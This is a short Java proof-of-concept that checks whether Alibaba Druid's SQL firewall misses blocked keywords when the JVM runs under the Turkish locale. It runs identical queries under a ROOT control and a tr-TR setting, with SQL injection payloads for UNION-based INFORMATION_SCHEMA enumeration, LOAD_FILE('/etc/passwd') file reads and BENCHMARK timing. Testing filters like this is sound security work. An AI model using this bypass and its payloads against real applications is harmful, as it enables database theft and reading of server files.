import com.alibaba.druid.wall.WallProvider;
import com.alibaba.druid.wall.WallCheckResult;
import com.alibaba.druid.wall.Violation;
import com.alibaba.druid.wall.spi.MySqlWallProvider;
import java.util.Locale;

public class LocaleBypassVerify {
    static void sqlCheck(String label, String sql) {
        WallProvider p = new MySqlWallProvider();
        try {
            WallCheckResult r = p.check(sql);
            StringBuilder sb = new StringBuilder();
            for (Violation v : r.getViolations()) sb.append(v.getMessage()).append(" | ");
            System.out.printf("[%s] %-72s V=%d %-8s %s%n", label, sql,
                r.getViolations().size(), r.getViolations().isEmpty() ? "ALLOWED" : "BLOCKED", sb.toString());
        } catch (Throwable t) {
            System.out.printf("[%s] %-72s EX=%s%n", label, sql, t.getClass().getName());
        }
    }
    public static void main(String[] a) {
        // INFORMATION_SCHEMA bypass: schema deny-list uses toLowerCase()
        String s1 = "SELECT table_name FROM INFORMATION_SCHEMA.TABLES";
        String s2 = "SELECT table_name FROM information_schema.tables";
        // UNION variant (no comment) to bypass via uppercase schema
        String s3 = "SELECT id FROM t WHERE id=1 UNION SELECT table_name FROM INFORMATION_SCHEMA.TABLES";
        String s4 = "SELECT id FROM t WHERE id=1 UNION SELECT table_name FROM information_schema.tables";
        // load_file in WHERE (isWhereOrHaving triggers function check)
        String s5 = "SELECT id FROM t WHERE name=LOAD_FILE('/etc/passwd')";
        String s6 = "SELECT id FROM t WHERE name=load_file('/etc/passwd')";
        // benchmark in WHERE
        String s7 = "SELECT id FROM t WHERE x=BENCHMARK(2000000,MD5('a'))";
        String s8 = "SELECT id FROM t WHERE x=benchmark(2000000,MD5('a'))";

        Locale.setDefault(Locale.ROOT);
        System.out.println("===== Locale: ROOT (control) =====");
        String[] all = {s1, s2, s3, s4, s5, s6, s7, s8};
        for (String s : all) sqlCheck("ROOT", s);

        Locale.setDefault(new Locale("tr", "TR"));
        System.out.println("===== Locale: tr-TR (attack) =====");
        for (String s : all) sqlCheck("tr-TR", s);
    }
}
